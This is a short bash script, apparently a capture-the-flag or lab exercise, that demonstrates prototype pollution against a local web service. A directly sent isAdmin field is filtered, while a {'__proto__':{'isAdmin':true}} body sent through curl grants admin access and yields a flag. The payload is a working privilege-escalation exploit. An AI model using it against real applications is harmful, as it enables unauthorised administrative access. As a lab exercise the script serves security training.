#!/usr/bin/env bash
# 31 Prototype pollution from a Kali terminal: a direct isAdmin is filtered; {"__proto__":{"isAdmin":true}} is merged.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
N=http://localhost:5005
curl -s -X POST $N/api/reset >/dev/null
echo "[*] before: $(curl -s $N/api/admin)"
curl -s -X POST $N/api/profile -d '{"isAdmin":true}'; echo "   <- direct property"
curl -s -X POST $N/api/profile -d '{"__proto__":{"isAdmin":true}}'; echo "   <- polluted prototype"
curl -s $N/api/admin | tee /tmp/wk/w31; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w31 | head -1)"
